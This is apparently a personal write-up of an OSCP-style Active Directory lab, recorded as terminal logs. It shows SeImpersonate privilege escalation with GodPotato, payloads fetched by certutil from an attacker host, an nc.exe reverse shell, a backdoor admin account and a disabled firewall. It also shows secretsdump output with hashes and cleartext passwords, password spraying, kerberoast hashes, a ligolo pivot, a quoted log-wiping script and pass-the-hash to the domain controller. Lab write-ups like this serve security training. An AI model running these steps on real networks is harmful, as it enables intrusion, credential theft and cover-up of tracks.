Default credentials.
```
Eric.Wallows:EricLikesRunning800
```

## .141

| Port        | Service   |
| ----------- | --------- |
| 22          | SSH       |
| 80          | HTTP      |
| 81          | MSRPC     |
| 135         | MSRPC     |
| 139         | SMB       |
| 445         | SMB       |
| 5985        | wsman     |
| 5986        | wsmans    |
| 7680        | pando-pub |
| 49664-49696 | rpc       |
| 47001       | winrm     |

We check smb and add host to /etc/hosts. Afterward we enumerate the shares to see what perms we have
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ netexec smb 192.168.150.141 -u Eric.Wallows -p 'EricLikesRunning800' --generate-hosts-file hosts
SMB         192.168.150.141 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.150.141 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ cat hosts
192.168.150.141     MS01.oscp.exam MS01

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ sudo nano /etc/hosts      
[sudo] password for kali: 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ netexec smb 192.168.150.141 -u Eric.Wallows -p 'EricLikesRunning800' --shares                   
SMB         192.168.150.141 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.150.141 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         192.168.150.141 445    MS01             [*] Enumerated shares
SMB         192.168.150.141 445    MS01             Share           Permissions     Type       Remark
SMB         192.168.150.141 445    MS01             -----           -----------     ----       ------
SMB         192.168.150.141 445    MS01             ADMIN$                          DISKTREE   Remote Admin
SMB         192.168.150.141 445    MS01             C$                              DISKTREE   Default share
SMB         192.168.150.141 445    MS01             IPC$            READ            IPC        Remote IPC
SMB         192.168.150.141 445    MS01             setup           READ            DISKTREE   

```

We enumerate the shares further but there is nothing much we find.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ impacket-smbclient oscp.exam/Eric.Wallows:'EricLikesRunning800'@192.168.150.141
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# ls
[-] No share selected
# use setup
# ls
drw-rw-rw-          0  Mon Nov 14 09:28:29 2022 .
drw-rw-rw-          0  Mon Nov 14 09:28:29 2022 ..
-rw-rw-rw-     441224  Mon Nov 14 09:28:29 2022 Autologon64.exe
-rw-rw-rw-        487  Fri Nov 11 02:21:14 2022 clean.ps1
-rw-rw-rw-  261082544  Thu Nov 10 06:11:00 2022 sql.exe
-rw-rw-rw-  709679272  Thu Nov 10 05:30:43 2022 studio.exe

## clean.ps1
wevtutil el | % { wevtutil cl "$_" }
Remove-Item "C:\Users\*\AppData\Roaming\Microsoft\Windows\Recent\*" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Users\*\AppData\Local\Temp\*" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "C:\`$Recycle.Bin\*" -Recurse -Force -ErrorAction SilentlyContinue
Clear-RecycleBin -Force
```

Find out we can login with evil-winrm.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ netexec winrm 192.168.150.141 -u Eric.Wallows -p 'EricLikesRunning800'    
WINRM       192.168.150.141 5985   MS01             [*] Windows 10 / Server 2019 Build 19041 (name:MS01) (domain:oscp.exam) 
WINRM       192.168.150.141 5985   MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)

──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ evil-winrm -i 192.168.150.141 -u Eric.Wallows -p 'EricLikesRunning800'
```

```
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> whoami /all

USER INFORMATION
----------------

User Name         SID
================= ==============================================
oscp\eric.wallows S-1-5-21-2610934713-1581164095-2706428072-7605


GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users      Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                 Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

We have SeImpersonatePrivilege. We can try to run Godpotato or Printspoofer for privesc.
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://192.168.45.205/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.205/nc.exe nc.exe

./Godpotato.exe -cmd "cmd /c C:\Windows\Temp\nc.exe 192.168.45.205 135 -e cmd.exe"
```

We obtain another shell at 135 as nt authority. Tried to establish RDP but could not.
```
#To create a user named api with a password of Dork123!  
net user api Dork123! /add  
  
#To add to the administrator and RDP groups  
net localgroup Administrators api /add  
net localgroup 'Remote Desktop Users' api /add

reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f;reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f;netsh advfirewall set allprofiles state off

// extra
sc config TermService start= auto
net start TermService
net start UmRdpService
```

Add Eric.Wallows instead and dump the secrets
```
net localgroup Administrators Eric.Wallows /add

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ impacket-secretsdump oscp.exam/Eric.Wallows:'EricLikesRunning800'@192.168.150.141
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa5403534b0978445a2df2d30d19a7980
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3c4495bbd678fac8c9d218be4f2bbc7b:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:11ba4cb6993d434d8dbba9ba45fd9011:::
Mary.Williams:1002:aad3b435b51404eeaad3b435b51404ee:9a3121977ee93af56ebd0ef4f527a35e:::
support:1003:aad3b435b51404eeaad3b435b51404ee:d9358122015c5b159574a88b3c0d2071:::
cloudbase-init:1004:aad3b435b51404eeaad3b435b51404ee:87a76ec888bd45b0e86d14f2e3637119:::
Admin:1005:aad3b435b51404eeaad3b435b51404ee:3998303c5c1ecc5679f6313eca7e14fa:::
api:1006:aad3b435b51404eeaad3b435b51404ee:7806d0cce467746ab0510362b6af29fc:::
[*] Dumping cached domain logon information (domain/username:hash)
OSCP.EXAM/celia.almeda:$DCC2$10240#celia.almeda#cdfd82ed5ad093e2774bb0cb51805515: (2025-10-17 23:50:22+00:00)
OSCP.EXAM/Administrator:$DCC2$10240#Administrator#a3a38f45ff2adaf28e945577e9e2b57a: (2022-11-10 10:06:42+00:00)
OSCP.EXAM/web_svc:$DCC2$10240#web_svc#130379745455ae62bbf41faa0572f6d3: (2022-11-14 08:58:38+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
OSCP\MS01$:aes256-cts-hmac-sha1-96:9787d3d45f49c13f4244b38fe3d7c40caec6946ff22ac102b2278e313abe83ae
OSCP\MS01$:aes128-cts-hmac-sha1-96:60e9779af36a5fdfd1511333371aa475
OSCP\MS01$:des-cbc-md5:3b98233e20ea6264
OSCP\MS01$:plain_password_hex:0a53d40c1e217a33e4b25c6952a8ce8547d8f0c08703d22a8579e80aa64ab6ecbd3f166c4d4477853dfb4102db861fad9f8c36703f75db8827d7b3495a2d03eae6b756be32cc0ce5328a2ba5e251c7d2caf53d6fdbe2ae34d825bf37a57c8a45e55e2bc89b7b35d385173cce8218ed653cb8a2b6f6e1c1930728f46e3a62f9e7a1eda1fce37f869804355651bb8010717588ec4e98a54064880af746ff5c1f4b28d35af833e8b77235508fb69ba9680a6a2a4f03cad4b60a340836078754732b6be56c1ed2d755f4e1130579f2524ccfc1e87da33a2cd0079f23255be97fd739d9bd1895fba0978ed5b1a576ca9c37e9
OSCP\MS01$:aad3b435b51404eeaad3b435b51404ee:cbe2aba6fb6a9a54c889087fab8afeba:::
[*] DefaultPassword 
oscp.exam\celia.almeda:7k8XHk3dMtmpnC7
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x14cc9accbb06d4af8f07295749933b06cf0d6dfd
dpapi_userkey:0x4c31eb802e3529d34f198a0473a6745cf5948527
[*] NL$KM 
 0000   F1 9F 8D 0A 3D 6B 2D 13  69 96 2E 4C 32 4D C3 66   ....=k-.i..L2M.f
 0010   D5 36 97 AB 1F 0B F2 38  11 3E DF 05 AE DF 31 70   .6.....8.>....1p
 0020   C0 E3 97 A0 08 31 A9 2A  E3 88 48 DD 2C 88 86 56   .....1.*..H.,..V
 0030   83 C9 79 90 03 D5 9D 28  C1 BE 33 D6 0E 7B B7 9B   ..y....(..3..{..
NL$KM:f19f8d0a3d6b2d1369962e4c324dc366d53697ab1f0bf238113edf05aedf3170c0e397a00831a92ae38848dd2c88865683c9799003d59d28c1be33d60e7bb79b
[*] _SC_cloudbase-init 
cloudbase-init:AvrERryRQTEwxdAGzM7c
[*] _SC_wampapache64 
Mary.Williams:69jHwjGN2bPQFvJ
[*] _SC_wampmariadb64 
Mary.Williams:69jHwjGN2bPQFvJ
[*] _SC_wampmysqld64 
Mary.Williams:69jHwjGN2bPQFvJ
```

Two credentials `Mary.Williams:69jHwjGN2bPQFvJ` and `celia.almeda:7k8XHk3dMtmpnC7`. Enumerate all the domain users.
```
C:\Windows\Temp>net users /domain
net users /domain
The request will be processed at a domain controller for domain oscp.exam.


User accounts for \\DC01.oscp.exam

-------------------------------------------------------------------------------
Administrator            Aimee.Hunt               Carol.Webb               
celia.almeda             Chelsea.Byrne            Donna.Johnson            
Emily.Bishop             eric.wallows             Frank.Farrell            
Georgina.Begum           Guest                    Jamie.Thomas             
Jane.Booth               Janice.Turner            Joan.North               
john.dorian              Kenneth.Coles            krbtgt                   
Lawrence.Kay             Leonard.Morris           Linda.Patel              
Luke.Martin              Oliver.Gray              Sandra.Craig             
Shane.Mitchell           sql_svc                  Thomas.Robinson          
tom.kinney               tom_admin                web_svc                  
The command completed with one or more errors.
```

Ligolo to pivot into the inner domains.
```
# On kali
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# On windows target machine
certutil -urlcache -split -f http://192.168.45.205/agent.exe C:\Windows\Temp\agent.exe
agent.exe -connect 192.168.45.205:11601 -ignore-cert
```

```
# On kali
ligolo-ng proxy consoleCopy
session
start

## New kali session 
sudo ip route add 10.10.150.0/24 dev ligolo
```


## .140

| Port        | Service        |
| ----------- | -------------- |
| 53          | dns            |
| 88          | HTTP           |
| 135         | MSRPC          |
| 139, 445    | SMB            |
| 389         | LDAP           |
| 464         | kpasswd5       |
| 593         | http-rpc-epmap |
| 49664-49708 | rpc            |

Cred spray smb
```
========== Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.10.150.140 -u /tmp/tmp.nQKq6tAByh -p /tmp/tmp.xQ7KrAmE5f  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.150.140   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                 
SMB         10.10.150.140   445    DC01             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [-] oscp.exam\celia.almeda:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [-] oscp.exam\Mary.Williams:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.10.150.140 -u /tmp/tmp.nQKq6tAByh -p /tmp/tmp.xQ7KrAmE5f --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.150.140   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:DC01) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                      
SMB         10.10.150.140   445    DC01             [-] DC01\Mary.Williams:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [-] DC01\celia.almeda:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [-] DC01\Mary.Williams:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.150.140   445    DC01             [-] DC01\celia.almeda:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

Nothing from kerberoast and asreproast.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ faketime "$(ntpdate -q 10.10.150.140 | cut -d ' ' -f 1,2)" netexec ldap 10.10.150.140 -u celia.almeda -p '7k8XHk3dMtmpnC7' --kerberoasting kerberoast.txt
LDAP        10.10.150.140   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.150.140   389    DC01             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
LDAP        10.10.150.140   389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.10.150.140   389    DC01             [*] Total of records returned 2
LDAP        10.10.150.140   389    DC01             [*] sAMAccountName: web_svc, memberOf: [], pwdLastSet: 2022-11-11 02:11:19.795439, lastLogon: 2022-11-14 09:29:47.826775
LDAP        10.10.150.140   389    DC01             $krb5tgs$23$*web_svc$OSCP.EXAM$oscp.exam\web_svc*$89fdfb61a9e766b2ae2c2fda22a23ba2$e20164ff3965e54e97cc9f4a0bfb6a747fdff49bba366b6dd62dfece1341812531080e06b254ee6c08591e38256507a42bb0b767c475f99cb6a90883692eacbdffe84ae7472614e25361452f14b6de0da400732dba2071a6bd43d8c056fb0cc3226e1c256ca7b97ed7973f7fb21a423c4423622e72cfd268b7114f11296c94280d4c54bb78e02fac8530ee4007c82f871e04e0b193a37f4cd3076768fbc37466e8712f0e2d6d0a25ca05cff29fb5181dd224d5a82c217cbd31f76a6d9d91c9f9121f41b1eaac4e7ebb2d70f33306f8baaf3c8855d7d8eff8bcdac5288b56ef7d4b7ff8d0969ec0c69baa6677a76dfad6847ee6069a63c6a7aba1b9acba4e78f2db6081834203f808c30dec4e04ca4ab1fd31bee8e0d5ee305034faca30691fda5ceaf0ad5ea5f38a19bd9e6ddd35436177ea7275ba0d03bba2687a1a201cdedcc08d7b51214cb68ef60a4779e91d63bceb658288f4276b8e987d151788022ba35910234e38335f7b7c7069e36ad52a0a987670f964498271b7bd77a46d804c07beb897c68e06f509eebf2a9e19518b277797195bdfae65c7ab156ceae91877c5399354ccdb827be9c669a35c6827b1b320ff9dac8fe4b82fdfe785aa946a1c60438775f58c53751727de8135c5100a9adcb110f0777c27a3d2d32c6cbb6a933ecc0e159b1748ef3a8692fdadd5f3175f654c20440ecd34c5d6c178ba62bf9871057c723272db3d5b53d8050d5ae2a992ec8e38e0c4c83523fef5444964897395d6214d5fb30a971768519b9356ebaace39edb037d41e6f0a3ca78900ee767f8c42e82406077011180b8840fda00d5f7283505c59b400b35be0721f7341a1c56213385d5bbc4c58279add7896348644a9893e66d162264126f404515891fb6b06a56d7fa4602872b7fe473bca62057afd252004464c830cdbe20536c41c525e6f3884b746ac3b6f07ed5090e6cb839d55d1a5492b7580bad461fb1901ab014ab5cc803c61f224dc7a4130b20e9662587d3714e8d454ff1a289c1d0e892c2244d5708df0f399c01330e743bcfa0fbb2e2056eb73c05262ebe47161a211c3a8cacdfce3beddea1e67f9802dd51c2d176a97a508365c7c034a1ae00d06fd24b34cbb1be72ddb3b05f303982425c54867e886b868f2967b1f72d42a8444e90444ca32a606d82eae8f58749b9b3620043fbc55a1d1f00c74d5fa9e933a8440b099e06b6709e02c3f7e56dc8195637f888dd61c46dce705e5bd0f991fa48e1ec5a0c4f8969d1e2a7cf8243e05c46136fe7047fef0347700956c3cbc51a050716d6857f6ffba404fa21f47e8aeeb4cf36040fcaeaf8be65e40289e35fe9f3853fa0eecabeb298c416147b3af4655e2c7449a7fff7785dd6b5a3fca1393febf30f80adf150d07be045199d684a206eb97b3166ffbc82f492c819df3b7abcc82187f3a741a87910a652619ee4348919335d6f250a233887c16f157                                                                                                                 
LDAP        10.10.150.140   389    DC01             [*] sAMAccountName: sql_svc, memberOf: [], pwdLastSet: 2022-12-05 08:49:44.637096, lastLogon: 2022-11-10 06:15:51.783016
LDAP        10.10.150.140   389    DC01             $krb5tgs$23$*sql_svc$OSCP.EXAM$oscp.exam\sql_svc*$3cb38f05b363c43ceb37dea77fc61b64$52489e4c0cd5f84960eaaf5921ccd68a6b5505744c80046220d162bf46756c42ea7a706e2007eaab3c815e770fb09844b7dd9e3d259727922b3c73777873e3acfe94b85b270bbf537565a2e16f77007d8fb4322f348d2f2a2bdbf01f025049bba99007871d3c763e129999c7d913df4c5ac571fc12e6d031e32641820721853b0519050228d594261dfb2095e944500968de48180b177ec48d672d6ebdd3e97f6828a7726c953922fdcee9cfef075bee37d2935c39fa51a52c60e8aeb2654f6602ccefc25d7a1aa84d01261f8625b8d4c959ecef726b79f3515514e7b5efdf0f087997382cc2ff7f03a0fa2e6ea8f4593671b32afa63c7651505ae5733942356d45b044f93f2ad4109299b1135045f5e6897ba8ef2377e0b5f36a4b3a4031381b61b04d8d6f11ebe8f8b4fe547aa3662f0513873bbb928dc402267c0e06db24292120a71e515863784da6d764834d9008bc63a671690ff550455bda7040ec098ce4070fb9752cef0ae72632380cbe8a42badb8df5a8ec12535415cb47bdaaed0782685e29472edfb31ab2dd25b63997b67858002a5d581ca6db20c320250f4097d6595ce2f710125dbd712e968b22fe6b1a5f1ae063286a617eb08ad0aa8d759a63cce50cb3bb6eda1c334a9f9292ab7185e77a6121786d2d035d50428805fec373421ca4451c416e33781ea1077b6c13391da0f51a1af41e8fc799296f8fba1208722e3c93849ee791551731c69d1c719730e89d77154148fbab6c535faf67b0ae799f1c7525c0ff7fa2014e4898b35f3bad9c5847f3d40fa76997213bd8fad301abebfd4e4e94d63024dee4838aac5c85a4ea6917dcfb2c6b605e487f4bb5fa53daee5a1eed98fdd81625e381da9f95f2f2e15e8eac7f63f30075ab5606fa237c0b6a1f0a0fb9c83f66468fad2c9dccf937ff21e1a6cc8fbd8ff63e791c7dd6a55b8a2ef3e48a4a79293e7affc78c7335ab502b02d09a4184565cf95b5e66a77c37c4fd66ba6fceb8a7ca61edf11fcae4536352c08318dfb2c05f0a901018f6d38afdf008eec2998fb17d8580f4ea18bf01bad19a5f71ab9e0b75615a0fe474eb128d352a34b55d65f53b1fa1d559af3576395f1ad54e7870a0526a29dfb2e6e5ec8d9bb66aa44dee75bbaf434aa9aeef68b3b69b5f90b9314655baccfd3631d5b9223a829f6337d5cec9130d5050bc159e454c13aab4550ace3fc2c9dadb2df1a87b4f597c6727dd0e57124c114a7e3f2cccc6c8bc4e67f855fdadc65c96fc7513f02cf40052e24039779a7210dd4f6a13c855636c073bde51e68803eaa507b6f8d0f9867caf45f1d44ce5808b6c1052baa6cd19f06da789a990e05a64e712265d5320e8db0a48b5676ee053eb4de8d4fd28b1dce221564628b6e46d903cca831e5532006ff82b3b6d7cffc48b9b81e4c99fe530c18f50e7f450b11112c579f6e2e3cb7121172ce8bce5efbeed21c3c3d918b4f5f                      

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ netexec ldap 10.10.150.140 -u celia.almeda -p '7k8XHk3dMtmpnC7' --asreproast asrep.txt 
LDAP        10.10.150.140   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.150.140   389    DC01             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
LDAP        10.10.150.140   389    DC01             No entries found!
```

Capture bloodhound data.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ nxc ldap 10.10.150.140 -u celia.almeda -p '7k8XHk3dMtmpnC7' --bloodhound -c all --dns-server 10.10.150.140
LDAP        10.10.150.140   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.150.140   389    DC01             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
LDAP        10.10.150.140   389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts                                                                                                                                   
LDAP        10.10.150.140   389    DC01             Excluded collection methods: 
LDAP        10.10.150.140   389    DC01             Bloodhound data collection completed in 0M 6S
LDAP        10.10.150.140   389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.10.150.140   389    DC01             Found 0 certificate templates
LDAP        10.10.150.140   389    DC01             Found 0 Enterprise CAs
LDAP        10.10.150.140   389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.10.150.140_2026-12-03_125410_bloodhound.zip
```

## .140 
| Port        | Service  |
| ----------- | -------- |
| 135         | MSRPC    |
| 139, 445    | SMB      |
| 1433        | ms-sql-s |
| 5040        | kpasswd5 |
| 5985, 5986  | wsman    |
| 49664-49700 | rpc      |
Credspray creds against MS02. Can login with winrm
```
========== Testing protocol: winrm ==========

[*] Testing: winrm | Auth: Domain
[CMD] nxc winrm 10.10.150.142 -u /tmp/tmp.nFnwGI3TB3 -p /tmp/tmp.gH934FTraN  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Testing pair: Mary.Williams : 69jHwjGN2bPQFvJ
WINRM       10.10.150.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.150.142   5985   MS02             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ
[*] Testing pair: celia.almeda : 7k8XHk3dMtmpnC7
WINRM       10.10.150.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.150.142   5985   MS02             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 (Pwn3d!)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: winrm | Auth: Local
[CMD] nxc winrm 10.10.150.142 -u /tmp/tmp.nFnwGI3TB3 -p /tmp/tmp.gH934FTraN --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Testing pair: Mary.Williams : 69jHwjGN2bPQFvJ
WINRM       10.10.150.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.150.142   5985   MS02             [-] MS02\Mary.Williams:69jHwjGN2bPQFvJ
[*] Testing pair: celia.almeda : 7k8XHk3dMtmpnC7
WINRM       10.10.150.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.150.142   5985   MS02             [-] MS02\celia.almeda:7k8XHk3dMtmpnC7
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

Login with evilwinrm and we see a windows.old folder on the C:\. We download SAM and SYSTEM from system32 under that folder.
```
*Evil-WinRM* PS C:\windows.old\Windows\System32> download SAM
Info: Downloading C:\windows.old\Windows\System32\SAM to SAM   
Info: Download successful!
*Evil-WinRM* PS C:\windows.old\Windows\System32> download SYSTEM
Info: Downloading C:\windows.old\Windows\System32\SYSTEM to SYSTEM
Info: Download successful!
```


We run impacket-secretsdump to look at these files. LOCAL flag meaning cracking offline.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ impacket-secretsdump -system SYSTEM -sam SAM LOCAL
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x8bca2f7ad576c856d79b7111806b533d
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:acbb9b77c62fdd8fe5976148a933177a:::
tom_admin:1001:aad3b435b51404eeaad3b435b51404ee:4979d69d4ca66955c075c41cf45f24dc:::
Cheyanne.Adams:1002:aad3b435b51404eeaad3b435b51404ee:b3930e99899cb55b4aefef9a7021ffd0:::
David.Rhys:1003:aad3b435b51404eeaad3b435b51404ee:9ac088de348444c71dba2dca92127c11:::
Mark.Chetty:1004:aad3b435b51404eeaad3b435b51404ee:92903f280e5c5f3cab018bd91b94c771:::
[*] Cleaning up... 
```

In bloodhound we saw the `tom_admin` is the domain admin on DC01, so login to tom_admin with evilwinrm pass the hash.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/AD]
└─$ evil-winrm -i 10.10.150.140 -u tom_admin -H '4979d69d4ca66955c075c41cf45f24dc' 
```
